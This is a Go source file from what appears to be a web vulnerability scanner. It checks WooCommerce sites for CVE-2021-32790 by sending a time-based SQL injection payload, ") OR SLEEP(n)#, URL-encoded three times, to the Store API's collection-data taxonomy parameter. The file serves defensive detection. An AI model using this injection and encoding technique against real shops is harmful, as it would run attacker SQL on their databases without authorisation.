package apps

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(WooCommerce{}) }

const ruleWooCommerceSQLi = "app.wordpress.cve-2021-32790"

// wooCollectionData is the Store API route whose attribute counts take a
// taxonomy into SQL.
const wooCollectionData = "wp-json/wc/store/products/collection-data"

// wooTaxonomy is the taxonomy that closes the query's quote and
// parenthesis and sleeps, encoded twice more than a value is: WooCommerce
// decodes the taxonomy twice more before it reaches SQL, so a payload
// encoded once never does.
func wooTaxonomy(secs int) string {
	if secs == 0 {
		return "pa_color"
	}
	raw := fmt.Sprintf(`") OR SLEEP(%d)#`, secs)
	// Encoded three times: the server decodes one, WooCommerce two more,
	// with rawurldecode (a space is %20: it leaves "+" as it is).
	enc := func(v string) string { return strings.ReplaceAll(url.QueryEscape(v), "+", "%20") }
	return enc(enc(enc(raw)))
}

// WooCommerce checks WooCommerce for CVE-2021-32790 (3.3 to 5.5.0, with
// fixes in each branch): the Store API's collection-data route, open to
// anyone, decodes an attribute count's taxonomy twice more and puts it
// into SQL unescaped, so anyone runs SQL on the shop's database.
//
// Where the REST index lists the route, it asks it for attribute counts
// whose taxonomy closes the query and sleeps, encoded twice more (the
// generic SQL injection check's payloads, encoded once, don't reach SQL),
// timed (inject.ConfirmDelay: a control, the delay doubled). GET requests
// only; the query reads. 5.5.1 escapes it.
type WooCommerce struct{}

func (WooCommerce) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.woocommerce",
		Name: "WooCommerce Store API SQL injection (CVE-2021-32790)",
		Description: "On WordPress with WooCommerce, asks the Store API's collection-data route for attribute counts " +
			"whose taxonomy (encoded twice more, as WooCommerce decodes it) sleeps, timed with a control and the delay " +
			"doubled: SQL anyone runs. GET requests only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "wordpress", "woocommerce", "php", "sqli"},
		Rules:         []string{ruleWooCommerceSQLi},
	}
}

func (WooCommerce) Run(ctx context.Context, env *engine.Env) error {
	for _, base := range wordpressBases(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		index, err := env.HTTP.Get(ctx, base.ResolveReference(&url.URL{Path: "wp-json/wc/store"}).String())
		if err != nil || index.Response.StatusCode != http.StatusOK || !strings.Contains(string(index.Body), `collection-data`) {
			continue
		}
		route := base.ResolveReference(&url.URL{Path: wooCollectionData}).String()
		build := func(secs int) string {
			return route + "?calculate_attribute_counts%5B0%5D%5Bquery_type%5D=or&calculate_attribute_counts%5B0%5D%5Btaxonomy%5D=" +
				wooTaxonomy(secs)
		}
		var last *httpx.Exchange
		res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
			ex, err := env.HTTP.Get(ctx, build(secs))
			if err != nil {
				return 0, err
			}
			if secs > 0 && last == nil {
				last = ex
			}
			return ex.Duration, nil
		})
		if err != nil || !ok || last == nil {
			continue
		}
		ev := last.Evidence()
		ev.Payload = fmt.Sprintf(`calculate_attribute_counts[0][taxonomy]=") OR SLEEP(%d)# (URL-encoded twice more)`, res.Seconds)
		ev.Data = map[string]string{"timings": fmt.Sprint(res.Observed),
			"shown": fmt.Sprintf("an attribute count's taxonomy closing the query with a sleep, encoded twice more, delayed "+
				"the Store API as asked (%v, with controls and the delay doubled)", res.Observed)}
		env.Emit(finding.Finding{RuleID: ruleWooCommerceSQLi, Confidence: finding.ConfidenceFirm,
			Location: finding.Location{URL: route, Method: http.MethodGet, Parameter: "calculate_attribute_counts[0][taxonomy]", ParameterIn: "query"},
			Evidence: ev})
		return nil
	}
	return nil
}
